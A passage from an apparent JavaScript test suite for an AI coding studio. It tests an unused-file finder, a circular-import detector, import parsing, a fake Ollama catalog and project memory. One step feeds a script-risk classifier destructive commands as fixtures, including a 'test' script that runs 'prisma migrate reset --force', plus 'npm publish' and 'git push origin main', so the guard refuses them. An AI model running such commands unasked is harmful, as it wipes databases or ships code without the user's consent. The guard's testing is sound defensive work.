    const ipText = ignoredPath.lines.join(' ')
    if (/isn.t set up for backups/.test(ipText)) throw new Error('a tracked project with an ignored FILE is set up for backups: ' + ipText)
    if (!/ignore list/.test(ipText) || ignoredPath.band !== 'red') throw new Error('an ignored path has never been backed up — say so, in red: ' + JSON.stringify(ignoredPath))
    // R2: an ignored folder must not be told to "back up" — there is no button and it cannot work.
    const ignWS = workSafety({ isRepo: true, isRepoRoot: true, isIgnored: true, changedFiles: 0, lastCommitTs: Date.now() - 1000, sessionEdits: 2, restorePoints: 1, now: Date.now() })
    if (/back up to keep a permanent record/.test(ignWS.lines.join(' '))) throw new Error('an ignored folder cannot be backed up — do not instruct it: ' + JSON.stringify(ignWS.lines))
    if (!/somewhere outside it/.test(ignWS.lines.join(' '))) throw new Error('give the honest alternative instead: ' + JSON.stringify(ignWS.lines))
    return 'hand-offs read (build allowed, ship caught, missing=unknown+named, wrappers, --test); string fixtures ignored; refusal matches verdict; delete-path wording; capReason truth; ignored path/folder honesty'
  })

  await step('Wave 21 script guard: the AI cannot run a shortcut that deploys or wipes a database', async () => {
    const { classifyScript, scriptRefusal } = require(path.join(WORKDIR, 'shared', 'scriptrisk.js'))
    // THE headline catch: a safe-SOUNDING name whose body is destructive.
    const sneaky = classifyScript('test', { test: 'prisma migrate reset --force' })
    if (sneaky.risk !== 'risky' || !/prisma migrate reset/.test(sneaky.matched || '')) throw new Error('a script named "test" that resets the DB must be caught by its BODY: ' + JSON.stringify(sneaky))
    if (!/database/i.test(sneaky.why || '')) throw new Error('the reason must be in plain English: ' + sneaky.why)
    // THE headline false positive: a scary NAME with a harmless body must be allowed.
    const benign = classifyScript('deploy', { deploy: 'cp -r dist /tmp/staging' })
    if (benign.risk !== 'safe') throw new Error('a "deploy" that only copies files locally must be allowed — body beats name: ' + JSON.stringify(benign))
    // Real deploys are caught.
    for (const [name, body] of [['deploy', 'wrangler pages deploy dist'], ['ship', 'vercel --prod'], ['release', 'npm publish'], ['push', 'git push origin main']]) {
      const v = classifyScript(name, { [name]: body })
      if (v.risk !== 'risky') throw new Error(`"${body}" must be refused: ` + JSON.stringify(v))
    }
    // npm ALSO runs pre/post hooks — a postbuild deploy must not sneak through `npm run build`.
    const hook = classifyScript('build', { build: 'vite build', postbuild: 'wrangler pages deploy dist' })
    if (hook.risk !== 'risky') throw new Error('a postbuild hook that deploys must be caught via `npm run build`: ' + JSON.stringify(hook))
    // Indirection is followed, and a cycle must terminate instead of hanging.
    const chained = classifyScript('ship', { ship: 'npm run deploy', deploy: 'wrangler deploy' })
    if (chained.risk !== 'risky' || !chained.chain.includes('deploy')) throw new Error('an indirect `npm run deploy` must be followed: ' + JSON.stringify(chained))
    const cyclic = classifyScript('a', { a: 'npm run b', b: 'npm run a' })
    if (cyclic.risk !== 'safe') throw new Error('a cycle must terminate as safe, not hang or throw: ' + JSON.stringify(cyclic))
    // An undeclared script is harmless — npm just errors "Missing script".
    if (classifyScript('build', {}).risk !== 'safe') throw new Error('an undeclared script must stay allowed (npm errors on its own)')
    if (classifyScript('build', { build: 'vite build' }).risk !== 'safe') throw new Error('an ordinary build must NOT be refused — this is the intrusion regression')
    // HONEST DEGRADATION — unreadable package.json ⇒ judge by name and SAY it was a guess.
    const blind = classifyScript('deploy', null)
    if (blind.risk !== 'risky' || !blind.byNameOnly) throw new Error('unreadable scripts ⇒ name-only refusal flagged as a guess: ' + JSON.stringify(blind))
    const unknown = classifyScript('build', null)
    if (unknown.risk !== 'unknown' || !unknown.byNameOnly) throw new Error('an unremarkable name with unreadable scripts is "unknown", not a false "safe": ' + JSON.stringify(unknown))
    if (!/judged it by name/.test(scriptRefusal(blind))) throw new Error('the refusal must admit when it guessed: ' + scriptRefusal(blind))
    if (!/Terminal panel/.test(scriptRefusal(sneaky))) throw new Error('the refusal must offer the user a way to run it themselves')
    return 'classifyScript: body beats name both ways (test→reset caught, deploy→cp allowed); pre/post hooks, indirection + cycle-safe; undeclared/ordinary allowed; unreadable→byNameOnly guess'
  })

  await step('Project X-ray: unused files + fragile watchlist + circular-import tangles (pure folds)', async () => {
    const orphans = require(path.join(WORKDIR, 'shared', 'orphans.js'))
    const fragile = require(path.join(WORKDIR, 'shared', 'fragile.js'))
    const tangles = require(path.join(WORKDIR, 'shared', 'tangles.js'))
    // --- F1: Unused-File Finder — nobody imports it, not an entry, not a test, has symbols ---
    const arch = {
      nodes: [
        { path: 'src/a.js', symbols: 3, language: 'js', isEntry: false }, // imported by b → NOT unused
        { path: 'src/b.js', symbols: 2, language: 'js', isEntry: false }, // imports a; nobody imports b → unused
        { path: 'src/c.js', symbols: 5, language: 'js', isEntry: false }, // nobody imports → unused
        { path: 'src/main.js', symbols: 4, language: 'js', isEntry: true }, // entry → excluded
        { path: 'src/x.test.js', symbols: 2, language: 'js', isEntry: false }, // test → excluded
        { path: 'src/empty.js', symbols: 0, language: 'js', isEntry: false } // zero symbols → excluded
      ],
      edges: [{ from: 'src/b.js', to: 'src/a.js' }],
      externalDeps: []
    }
    const unPaths = orphans.findUnusedFiles(arch).files.map((f) => f.path).sort()
    if (JSON.stringify(unPaths) !== JSON.stringify(['src/b.js', 'src/c.js'])) throw new Error('unused must be exactly b.js + c.js (a=imported, main=entry, test/empty excluded): ' + JSON.stringify(unPaths))
    if (orphans.findUnusedFiles(null).files.length || orphans.findUnusedFiles({ nodes: [], edges: [], externalDeps: [] }).files.length) throw new Error('null/empty arch → [] (no throw)')
    // --- F2: Fragile watchlist — hotspot ∩ debt ---
    const fr = fragile.rankFragile([{ file: 'a.ts', commits: 9, churn: 200 }, { file: 'b.ts', commits: 1, churn: 5 }], [{ kind: 'oversized', path: 'a.ts', detail: '' }, { kind: 'todo', path: 'a.ts', detail: '' }])
    if (fr.needsGit || fr.files[0]?.path !== 'a.ts' || !fr.files[0].fragile) throw new Error('a.ts (hotspot+debt) must rank first + fragile: ' + JSON.stringify(fr))
    if (fr.files.some((f) => f.path === 'b.ts')) throw new Error('b.ts is busy but CLEAN → NOT on the fragile watchlist')
    const noGit = fragile.rankFragile([], [{ kind: 'oversized', path: 'z.ts', detail: '' }])
    if (!noGit.needsGit || !noGit.files.some((f) => f.path === 'z.ts')) throw new Error('no hotspots → debt-only list with needsGit true')
    if (fragile.rankFragile([{ file: 'a.ts', commits: 5, churn: 5 }], []).files.length !== 0) throw new Error('hotspots but no debt → zero fragile rows')
    if (fragile.rankFragile([{ file: '(project)', commits: 5, churn: 5 }], [{ kind: 'untested', path: '(project)', detail: '' }]).files.length !== 0) throw new Error('the synthetic (project) untested row must be skipped')
    // --- F3: Tangle Finder — circular imports ---
    const c2 = tangles.findCycles([{ from: 'A', to: 'B' }, { from: 'B', to: 'A' }])
    if (c2.cycles.length !== 1 || c2.cycles[0].files.join('') !== 'AB') throw new Error('A<->B must be exactly one [A,B] cycle: ' + JSON.stringify(c2.cycles))
    const c3 = tangles.findCycles([{ from: 'A', to: 'B' }, { from: 'B', to: 'C' }, { from: 'C', to: 'A' }])
    if (c3.cycles.length !== 1 || c3.cycles[0].files.length !== 3) throw new Error('A->B->C->A must be one 3-cycle: ' + JSON.stringify(c3.cycles))
    if (tangles.findCycles([{ from: 'A', to: 'B' }, { from: 'A', to: 'C' }]).cycles.length !== 0) throw new Error('a pure DAG must have zero cycles')
    if (tangles.findCycles([{ from: 'B', to: 'C' }, { from: 'C', to: 'B' }, { from: 'C', to: 'B' }]).cycles.length !== 1) throw new Error('a rotated/duplicate loop must dedupe to one entry')
    const dense = []
    for (let i = 0; i < 30; i++) for (let j = 0; j < 30; j++) if (i !== j) dense.push({ from: 'n' + i, to: 'n' + j })
    const dc = tangles.findCycles(dense)
    if (dc.cycles.length > 20) throw new Error('cycle count must be capped at 20: ' + dc.cycles.length)
    if (!dc.partial) throw new Error('a capped run must report partial:true')
    // --- Review round 1 regressions: every "clean" state must be TRUE, never an artefact of a dropped signal ---
    // (a) A real loop longer than the render cap must degrade to partial, NOT to a false "no tangles".
    const long = []
    for (let i = 0; i < 12; i++) long.push({ from: 'L' + i, to: 'L' + ((i + 1) % 12) })
    const lc = tangles.findCycles(long)
    if (lc.cycles.length !== 0 || !lc.partial) throw new Error('a 12-file loop is too long to show → zero cycles but partial TRUE (never a false clean): ' + JSON.stringify(lc))
    // (b) Cross-edge into a finished subtree (A→B, A→C, B→D, C→D, D→A) hides the [A,C,D] loop from a
    //     one-pass DFS — the report must still admit incompleteness rather than imply an exhaustive list.
    const cross = tangles.findCycles([{ from: 'A', to: 'B' }, { from: 'A', to: 'C' }, { from: 'B', to: 'D' }, { from: 'C', to: 'D' }, { from: 'D', to: 'A' }])
    if (!cross.cycles.length) throw new Error('the cross-edge graph does contain loops — at least one must surface')
    if (!cross.partial) throw new Error('an unenumerated cross-edge loop must set partial TRUE (no false completeness)')
    // Round 2: a DUPLICATE edge is not a second path — it must not fake incompleteness on a complete list.
    const dup = tangles.findCycles([{ from: 'A', to: 'B' }, { from: 'B', to: 'A' }, { from: 'A', to: 'B' }])
    if (dup.cycles.length !== 1 || dup.partial) throw new Error('a duplicate edge must not make a COMPLETE cycle list report partial: ' + JSON.stringify(dup))
    // Round 2: a plain DAG (no loop anywhere) must stay honestly clean — cross-edges alone are not tangles.
    const dagCross = tangles.findCycles([{ from: 'A', to: 'B' }, { from: 'A', to: 'C' }, { from: 'B', to: 'D' }, { from: 'C', to: 'D' }])
    if (dagCross.cycles.length || dagCross.partial) throw new Error('a DAG with cross-edges but NO loop must report clean + complete (no false alarm): ' + JSON.stringify(dagCross))
    // (c) Fragile: hotspot paths in a DIFFERENT namespace than debt (the monorepo-subfolder bug) must fall
    //     back to the messiest-files list, never render as "your busiest files look clean".
    const mism = fragile.rankFragile([{ file: 'apps/desktop/a.ts', commits: 9, churn: 200 }], [{ kind: 'oversized', path: 'a.ts', detail: '' }])
    if (!mism.files.length || !mism.noOverlap) throw new Error('disjoint hotspot/debt namespaces → debt-only fallback with noOverlap TRUE, never an empty "all clean" card: ' + JSON.stringify(mism))
    if (fragile.rankFragile([{ file: 'a.ts', commits: 5, churn: 5 }], []).noOverlap) throw new Error('no debt at all is genuinely clean → noOverlap must stay false')
    if (fr.noOverlap || noGit.noOverlap) throw new Error('a real hotspot∩debt hit (and the no-git path) must not claim noOverlap')
    // (d) Orphans: a lazily-imported and a barrel-re-exported file must NOT be called "safe to remove".
    const idx = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const imps = idx.extractImports("import a from './static'\nconst m = await import('./lazy')\nexport * from './barrel'\nexport { y } from './named'\nconst r = require('./req')\nimport './bare'\nimport {\n  z\n} from './multi'\nawait import(/* webpackChunkName: \"c\" */ './magic')\n")
    for (const want of ['./static', './lazy', './barrel', './named', './req', './bare', './multi', './magic']) {
      if (!imps.includes(want)) throw new Error(`extractImports must see ${want} — a missed edge makes a USED file look deletable: ` + JSON.stringify(imps))
    }
    // Round 2: the WIDER regex must not invent module paths. Each of these has NO import at all — a
    // phantom spec pollutes externalDeps/drift and (via a phantom edge) hides a genuinely dead file.
    const phantoms = [
      ['python', 'import os\nimport sys\n\nAPP_NAME = "my-service"\n'],
      ['python-from', 'import os\nfrom pathlib import Path\nNAME = "svc"\n'],
      ['import.meta', "import.meta.hot?.dispose\nexport const MODE = 'production'\n"],
      ['line-comment', "// const m = await import('./legacy/old')\n"],
      ['block-comment', "/*\n * require('./deleted')\n */\n"],
      ['jsdoc', "/** use import('./types') for typing */\n"],
      ['vite-ignore var', "const u = await import(/* @vite-ignore */ url)\nconst n = /* c */ 'lodash-es'\n"],
      ['word-boundary', "const noimport = myimport('./nope')\n"]
    ]
    for (const [name, src] of phantoms) {
      const got = idx.extractImports(src)
      if (got.length) throw new Error(`extractImports invented a module path from ${name}: ` + JSON.stringify(got))
    }
    // Round 2 (honesty): a project whose imports we can't parse must claim NOTHING, and framework-loaded
    // files must never be offered for deletion.
    const pyArch = { nodes: [{ path: 'a.py', symbols: 3, language: 'py', isEntry: false }, { path: 'b.py', symbols: 2, language: 'py', isEntry: false }], edges: [], externalDeps: [] }
    const pyRep = orphans.findUnusedFiles(pyArch)
    if (pyRep.files.length || !pyRep.partial) throw new Error('a project with zero readable imports must list nothing and report partial: ' + JSON.stringify(pyRep))
    const convArch = {
      nodes: [
        { path: 'pages/about.tsx', symbols: 2, language: 'tsx', isEntry: false },
        { path: 'functions/api/hook.ts', symbols: 2, language: 'ts', isEntry: false },
        { path: 'migrations/001_init.ts', symbols: 2, language: 'ts', isEntry: false },
        { path: 'vite.config.ts', symbols: 2, language: 'ts', isEntry: false },
        { path: 'src/types.d.ts', symbols: 2, language: 'ts', isEntry: false },
        { path: 'src/really-dead.ts', symbols: 4, language: 'ts', isEntry: false },
        { path: 'src/used.ts', symbols: 1, language: 'ts', isEntry: false }
      ],
      edges: [{ from: 'src/really-dead.ts', to: 'src/used.ts' }],
      externalDeps: []
    }
    const convPaths = orphans.findUnusedFiles(convArch).files.map((f) => f.path)
    if (JSON.stringify(convPaths) !== JSON.stringify(['src/really-dead.ts'])) throw new Error('framework-loaded files (pages/functions/migrations/config/.d.ts) must NEVER be offered for deletion: ' + JSON.stringify(convPaths))
    // A graph flagged partial by the indexer must propagate — the card softens "nobody imports it".
    if (!orphans.findUnusedFiles({ ...convArch, partial: true }).partial) throw new Error('arch.partial must propagate to the unused report')
    return 'unused=b+c (entry/test/empty/imported excluded, null-safe) + lazy/barrel/re-export edges seen; fragile=a.ts(hotspot∩debt)>b.ts-clean, no-git=debt-only, (project) skipped, namespace-mismatch→noOverlap fallback; tangles A<->B/3-cycle/DAG-0/dedupe/capped + long-loop & cross-edge stay honest'
  })

  await step('Graph honesty: a package sub-path stays a package; a builtin is not "unresolved"; a real alias still resolves', async () => {
    // Round 2 regressions in the fix that made the graph report `partial`. The suffix-matching fallback
    // (added so alias imports stop looking like dead files) must never eat a REAL dependency, and the
    // "we could not resolve this" flag must not fire on `import 'fs'` — that would caveat every card,
    // on every ordinary Node project, forever.
    const idx = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const mk = (name, files) => {
      const root = path.join(WORKDIR, name)
      for (const [rel, src] of Object.entries(files)) {
        fs.mkdirSync(path.join(root, path.dirname(rel)), { recursive: true })
        fs.writeFileSync(path.join(root, rel), src)
      }
      return root
    }
    // (a) 'react-dom/client' must NOT be suffix-matched onto a local src/client.ts: that would invent an
    //     edge AND drop react-dom from externalDeps, so Dependency Health would call an actively-used
    //     package "installed but never imported". `fs` must not make the graph partial.
    const rootA = mk('gh-a', {
      'package.json': JSON.stringify({ name: 'a', version: '1.0.0', dependencies: { 'react-dom': '^18.0.0' } }),
      'src/client.ts': 'export const apiClient = () => 1\n',
      'src/main.tsx': "import { createRoot } from 'react-dom/client'\nimport { readFileSync } from 'fs'\nexport const boot = () => createRoot\n"
    })
    const a = idx.architectureMap(rootA, { full: true })
    if (!a.externalDeps.some((d) => d.name === 'react-dom')) throw new Error('a declared package sub-path must stay a DEPENDENCY, never an invented edge: ' + JSON.stringify(a.externalDeps))
    if (a.edges.some((e) => e.to === 'src/client.ts')) throw new Error("'react-dom/client' must not become an edge to the local src/client.ts: " + JSON.stringify(a.edges))
    if (a.partial) throw new Error('a small project whose only unknown spec is the node builtin `fs` must NOT be partial: ' + JSON.stringify(a))
    // (b) A genuine custom alias still resolves to an in-project edge (that is why the fallback exists),
    //     and an alias we CANNOT resolve marks the graph partial instead of silently losing the edge.
    const rootB = mk('gh-b', {
      'package.json': JSON.stringify({ name: 'b', version: '1.0.0', dependencies: { react: '^18.0.0' } }),
      'src/renderer/src/App.tsx': 'export const App = () => null\n',
      'src/main.tsx': "import { App } from '@renderer/src/App'\nimport { useState } from 'react'\nexport const boot = () => App\n"
    })
    const b = idx.architectureMap(rootB, { full: true })
    if (!b.edges.some((e) => e.from === 'src/main.tsx' && e.to === 'src/renderer/src/App.tsx')) throw new Error('a unique alias suffix match must still create the edge: ' + JSON.stringify(b.edges))
    if (b.partial) throw new Error('every import resolved or declared → NOT partial: ' + JSON.stringify(b))
    const rootC = mk('gh-c', {
      'package.json': JSON.stringify({ name: 'c', version: '1.0.0' }),
      'src/main.tsx': "import log from 'utils/log'\nexport const boot = () => log\n"
    })
    if (!idx.architectureMap(rootC, { full: true }).partial) throw new Error('an unresolvable alias-shaped import must mark the graph partial (a lost in-project edge)')
    return 'react-dom/client stays a dep (no phantom edge, no false "unused package"); builtin fs ≠ partial; @renderer alias still resolves; unresolvable alias → partial'
  })

  await step('git log capture keeps the NEWEST commits (head), not the oldest 20 KB', async () => {
    // gitHotspots ranks "your busiest files" from `git log`, which prints NEWEST FIRST. The shared
    // capture buffer kept the LAST 20 KB, so on any repo with real history the ranking was computed
    // from the OLDEST commits and every recent change was thrown away.
    const term = require(path.join(WORKDIR, 'main', 'terminal.js'))
    const script = path.join(WORKDIR, 'many-lines.sh')
    fs.writeFileSync(script, '#!/bin/sh\ni=0\nwhile [ $i -lt 3000 ]; do echo "line-$i-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"; i=$((i+1)); done\n')
    fs.chmodSync(script, 0o755)
    const tailRun = await term.execStream(`sh ${JSON.stringify(script)}`, WORKDIR, () => {}, 60_000).done
    if (!/line-2999-/.test(tailRun.output) || /line-0-/.test(tailRun.output)) throw new Error('default capture must keep the TAIL (a build error is at the bottom)')
    const headRun = await term.execStream(`sh ${JSON.stringify(script)}`, WORKDIR, () => {}, 60_000, { keep: 'head' }).done
    if (!/line-0-/.test(headRun.output)) throw new Error('keep:head must retain the FIRST output — the newest commits of a git log')
    if (headRun.output.length > 20_000) throw new Error('keep:head must still respect the cap')
    const big = await term.execStream(`sh ${JSON.stringify(script)}`, WORKDIR, () => {}, 60_000, { keep: 'head', max: 4_000_000 }).done
    if (!/line-0-/.test(big.output) || !/line-2999-/.test(big.output)) throw new Error('a raised cap must hold the whole log (400 commits of numstat)')
    return 'default=tail (build errors); keep:head retains the newest git-log commits; raised max holds a full history'
  })

  await step('Air-gapped model catalog: installed-vs-available via fake ollama; missing binary degrades', async () => {
    const mods = require(path.join(WORKDIR, 'main', 'models.js'))
    const fake = path.join(WORKDIR, 'fake-ollama.sh')
    // The list holds one CURATED model (qwen) and one the user pulled themselves (codellama),
    // so both halves of the catalog are covered.
    fs.writeFileSync(fake, '#!/bin/sh\ncase "$1" in\n  --version) echo "ollama version 0.1.0"; exit 0 ;;\n  list) printf "NAME\\tID\\tSIZE\\tMODIFIED\\nqwen2.5-coder:latest\\tabc\\t4.7 GB\\t1 day\\ncodellama:13b\\tdef\\t7.4 GB\\t2 days\\n"; exit 0 ;;\n  *) exit 1 ;;\nesac\n')
    fs.chmodSync(fake, 0o755)
    const prev = process.env.STUDIO_OLLAMA_BIN
    process.env.STUDIO_OLLAMA_BIN = fake
    try {
      const cat = await mods.modelCatalog()
      if (!cat.available || cat.state !== 'ready') throw new Error('fake ollama should report ready: ' + JSON.stringify(cat.state))
      if (typeof cat.totalMemoryGb !== 'number' || cat.totalMemoryGb <= 0) throw new Error('catalog must report this machine\'s RAM')
      if (!cat.models.every((m) => typeof m.fitsMemory === 'boolean')) throw new Error('every model needs a fitsMemory verdict')
      // A model the user pulled themselves must be listed, not hidden behind the curated six.
      const mine = cat.others.find((m) => m.name === 'codellama:13b')
      if (!mine || !mine.installed) throw new Error('an uncurated installed model must appear in others: ' + JSON.stringify(cat.others))
      const qwen = cat.models.find((m) => m.name === 'qwen2.5-coder')
      if (!qwen || !qwen.installed) throw new Error('installed model (qwen, via list) not detected: ' + JSON.stringify(qwen))
      if (qwen.pullCommand !== 'ollama pull qwen2.5-coder') throw new Error('pull command wrong: ' + qwen.pullCommand)
      const other = cat.models.find((m) => m.name !== 'qwen2.5-coder')
      if (!other || other.installed) throw new Error('a non-installed model was wrongly marked installed: ' + JSON.stringify(other))
      // Daemon down: `--version` exits 0 but `list` fails → available:true, nothing installed, no throw.
      const down = path.join(WORKDIR, 'fake-ollama-down.sh')
      fs.writeFileSync(down, '#!/bin/sh\ncase "$1" in\n  --version) echo "ollama version 0.1.0"; exit 0 ;;\n  *) echo "could not connect to ollama app" 1>&2; exit 1 ;;\nesac\n')
      fs.chmodSync(down, 0o755)
      process.env.STUDIO_OLLAMA_BIN = down
      const dn = await mods.modelCatalog()
      // Changed deliberately: this used to assert `available: true` for a daemon that is DOWN,
      // which is what made the panel say "detected" while every local request failed. A stopped
      // daemon is its own state, and it is not available.
      if (dn.available || dn.state !== 'stopped') throw new Error('daemon-down must report state=stopped, available=false: ' + JSON.stringify(dn.state))
      if (dn.models.some((m) => m.installed)) throw new Error('daemon-down cannot know what is installed')
      // A missing ollama binary must degrade to not-installed + nothing installed, NEVER throw,
      // and must carry the install command the UI offers to copy.
      process.env.STUDIO_OLLAMA_BIN = path.join(WORKDIR, 'no-such-ollama-xyz')
      const off = await mods.modelCatalog()
      if (off.available || off.state !== 'not-installed') throw new Error('missing ollama should degrade: ' + JSON.stringify(off.state))
      if (off.models.some((m) => m.installed)) throw new Error('missing ollama cannot report installed models')
      if (!off.install || !off.install.command || !/^https?:\/\//.test(off.install.url)) throw new Error('missing ollama must offer a real install command + URL: ' + JSON.stringify(off.install))
      if (!off.models.length) throw new Error('recommended list should still show when ollama is missing')
      // startOllama must not pretend: with no binary there is nothing to start.
      if ((await mods.startOllama()) !== 'not-installed') throw new Error('startOllama must report not-installed when the binary is absent')
    } finally {
      if (prev === undefined) delete process.env.STUDIO_OLLAMA_BIN
      else process.env.STUDIO_OLLAMA_BIN = prev
    }
    return 'ready/stopped/not-installed are distinct states; uncurated installed models listed; RAM fit reported; missing binary degrades with an install command'
  })

  await step('A plain website is detected as one even when it has a package.json', async () => {
    const { ProcessManager } = require(path.join(WORKDIR, 'main', 'process-manager.js'))
    const pm = new ProcessManager()
    const site = path.join(WORKDIR, 'plain-site')
    fs.rmSync(site, { recursive: true, force: true })
    fs.mkdirSync(site, { recursive: true })
    fs.writeFileSync(path.join(site, 'index.html'), '<h1>hello</h1>')

    // No package.json at all — the case that always worked.
    if (pm.inspectProject(site).framework !== 'static-html') throw new Error('a bare index.html folder must be static-html')

    /* WITH a package.json — the case a real user hits the moment they run `npm init`. This used to
       report framework "unknown" with no dev script, so Run preview failed with "No dev/start
       script" on a folder whose index.html the built-in static server can serve perfectly well. */
    fs.writeFileSync(path.join(site, 'package.json'), JSON.stringify({ name: 'plain-site', version: '1.0.0' }))
    const withPkg = pm.inspectProject(site)
    if (withPkg.framework !== 'static-html') throw new Error(`a package.json must not hide a plain website: got ${withPkg.framework}`)
    if (withPkg.devScript !== null) throw new Error('a static site has no dev script to run')

    // A real node project must NOT be mistaken for a static site just because it has an index.html.
    fs.writeFileSync(
      path.join(site, 'package.json'),
      JSON.stringify({ name: 'real-app', version: '1.0.0', scripts: { dev: 'vite' }, devDependencies: { vite: '^5' } })
    )
    const real = pm.inspectProject(site)
    if (real.framework !== 'vite' || real.devScript !== 'dev') throw new Error(`a real vite app must still be detected: ${JSON.stringify(real)}`)
    return 'bare folder + folder with a bare package.json → static-html; a real vite app is untouched'
  })

  await step('Angular projects are detected, and ones served by plain Vite get the click-to-edit runner', async () => {
    const { ProcessManager } = require(path.join(WORKDIR, 'main', 'process-manager.js'))
    const pm = new ProcessManager()
    const dir = path.join(WORKDIR, 'angular-detect')
    fs.rmSync(dir, { recursive: true, force: true })
    fs.mkdirSync(dir, { recursive: true })
    const inspect = (dependencies, scripts = { start: 'x' }) => {
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'a', scripts, dependencies }))
      return pm.inspectProject(dir)
    }
    const vite = inspect({ '@angular/core': '^18', vite: '^5' }, {})
    if (vite.framework !== 'angular' || vite.viteRunner !== true) throw new Error(`Angular on Vite: ${JSON.stringify(vite)}`)
    // The CLI has its own server: running such a project through Vite would not work.
    const cli = inspect({ '@angular/core': '^18', '@angular/cli': '^18', vite: '^5' })
    if (cli.framework !== 'angular' || cli.viteRunner || cli.devScript !== 'start') throw new Error(`Angular CLI: ${JSON.stringify(cli)}`)
    for (const [deps, want] of [[{ next: '14', react: '18' }, 'next'], [{ vite: '5' }, 'vite'], [{ vue: '3' }, 'vue'], [{ svelte: '4' }, 'svelte'], [{ react: '18' }, 'react'], [{ lodash: '4' }, 'unknown']]) {
      const got = inspect(deps)
      if (got.framework !== want || got.viteRunner) throw new Error(`${JSON.stringify(deps)} → ${JSON.stringify(got)}`)
    }
    return 'Angular + Vite → stamped runner; Angular CLI → its own script; other frameworks unchanged'
  })

  await step('Project Memory: retrieval is budgeted, deterministic, and never drops a forbidden rule', async () => {
    const mem = require(path.join(WORKDIR, 'main', 'memory.js'))
    const proj = path.join(WORKDIR, 'mem-project')
    fs.rmSync(proj, { recursive: true, force: true })
    fs.mkdirSync(proj, { recursive: true })

    mem.remember(proj, { kind: 'forbidden', text: 'Never touch the production database.' })
    mem.remember(proj, { kind: 'business-rule', text: 'Prices are records, never charges.' })
    mem.remember(proj, { kind: 'goal', text: 'Ship a checkout flow for Egyptian pharmacies.' })
    mem.remember(proj, { kind: 'convention', text: 'Components live in src/components and are PascalCase.' })
    // Enough noise that the budget has to actually choose.
    for (let i = 0; i < 200; i++) mem.remember(proj, { kind: 'idea', text: `Unrelated passing thought number ${i}` })

    const r = mem.retrieve(proj, 'add a discount field to the checkout page')
    if (r.entries.length > 12) throw new Error(`retrieval must stay within its budget, got ${r.entries.length}`)
    if (r.entries.reduce((n, e) => n + e.text.length, 0) > 2000) throw new Error('retrieval blew the character budget')
    if (r.omitted <= 0) throw new Error('with 200 spare entries, the count of what did not fit must be reported, not hidden')

    // The two kinds that must never be missed, whatever the task happens to mention.
    const kinds = r.entries.map((e) => e.kind)
    if (!kinds.includes('forbidden')) throw new Error('a forbidden rule was dropped from retrieval')
    if (!kinds.includes('business-rule')) throw new Error('a business rule was dropped from retrieval')
    // Task-relevant beats generic: "checkout" should pull the goal in ahead of 200 stray ideas.
    if (!r.entries.some((e) => /checkout/i.test(e.text))) throw new Error('retrieval ignored the task text')

    // Same store + same task ⇒ same result. Agent behaviour has to be reproducible.
    const again = mem.retrieve(proj, 'add a discount field to the checkout page')
    if (JSON.stringify(again.entries.map((e) => e.id)) !== JSON.stringify(r.entries.map((e) => e.id))) {
      throw new Error('retrieval is not deterministic')
    }

    // The prompt block is bounded, labelled, and empty when there is nothing to say.
    const prompt = mem.memoryPrompt(proj, 'add a discount field to the checkout page')
    if (!/NEVER DO THIS/.test(prompt)) throw new Error('the forbidden rule must be labelled unmissably in the prompt')
    if (prompt.length > 3000) throw new Error(`the memory prompt must stay small, got ${prompt.length} chars`)
    if (mem.memoryPrompt(path.join(WORKDIR, 'no-such-project'), 'anything') !== '') {
      throw new Error('a project with no memory must contribute nothing to the prompt')
    }
    return `budget held (${r.entries.length} of ${r.entries.length + r.omitted}); forbidden + business rules always present; deterministic`
  })

  await step('Project Memory: user beats AI on the same key, stale entries drop out, tombstones work', async () => {
    const mem = require(path.join(WORKDIR, 'main', 'memory.js'))
    const proj = path.join(WORKDIR, 'mem-project2')
    fs.rmSync(proj, { recursive: true, force: true })
    fs.mkdirSync(proj, { recursive: true })

    // Conflicting facts under one key: the agent's inference must not overwrite the user's statement.
    mem.remember(proj, { kind: 'convention', text: 'Indent with two spaces.', key: 'convention:indent', source: 'user' })
    mem.remember(proj, { kind: 'convention', text: 'Indent with tabs.', key: 'convention:indent', source: 'agent' })
    let live = mem.active(proj).filter((e) => e.key === 'convention:indent')
    if (live.length !== 1) throw new Error(`one key must resolve to one live entry, got ${live.length}`)
    if (!/two spaces/.test(live[0].text)) throw new Error('a user statement must outrank an AI inference on the same key')

    // A later USER correction does supersede the earlier user entry.
    mem.remember(proj, { kind: 'convention', text: 'Indent with four spaces.', key: 'convention:indent', source: 'user' })
    live = mem.active(proj).filter((e) => e.key === 'convention:indent')
    if (live.length !== 1 || !/four spaces/.test(live[0].text)) throw new Error('a newer user entry must supersede the older one')
    // History is kept, not destroyed.
    if (!mem.list(proj).some((e) => /two spaces/.test(e.text) && e.supersededBy)) {
      throw new Error('the superseded entry must be kept with a pointer to what replaced it')
    }

    // An entry about a file that no longer exists is marked stale and stops being injected.
    fs.writeFileSync(path.join(proj, 'temp.ts'), 'export const x = 1\n')
    mem.remember(proj, { kind: 'file', text: 'temp.ts holds the pricing table.', files: ['temp.ts'] })
    if (mem.retrieve(proj, 'pricing table').entries.some((e) => /temp\.ts/.test(e.text)) === false) {
      throw new Error('a live file entry should be retrievable')
    }
    fs.rmSync(path.join(proj, 'temp.ts'))
    if (mem.active(proj).find((e) => /temp\.ts/.test(e.text))?.stale !== true) throw new Error('an entry naming a deleted file must be marked stale')
    if (mem.retrieve(proj, 'pricing table').entries.some((e) => /temp\.ts/.test(e.text))) {
      throw new Error('a stale entry must not be injected')
    }

    // Forgetting is a tombstone, not a deletion — the log is append-only and recoverable.
    const goal = mem.remember(proj, { kind: 'goal', text: 'Launch in Cairo first.' })
    mem.forget(proj, goal.id)
    if (mem.active(proj).some((e) => e.id === goal.id)) throw new Error('a forgotten entry must leave the active set')
    if (!mem.list(proj).some((e) => e.id === goal.id)) throw new Error('a forgotten entry must still exist in the log')

    // A corrupt line must never take the store down.
    const store = path.join(app.getPath('userData'), 'memory', require('node:crypto').createHash('sha1').update(proj).digest('hex') + '.jsonl')
    fs.appendFileSync(store, '{ not json at all\n')
    if (mem.active(proj).length === 0) throw new Error('a corrupt line must not discard the rest of the store')
    return 'user > AI on a shared key; newer user supersedes; stale files drop out; tombstones keep history; corrupt line survived'
  })

  await step('Project Memory: the shared ATOMIC-MEMORY.md round-trips and imports what it alone knows', async () => {
    const mem = require(path.join(WORKDIR, 'main', 'memory.js'))
    const memfile = require(path.join(WORKDIR, 'main', 'memory-file.js'))
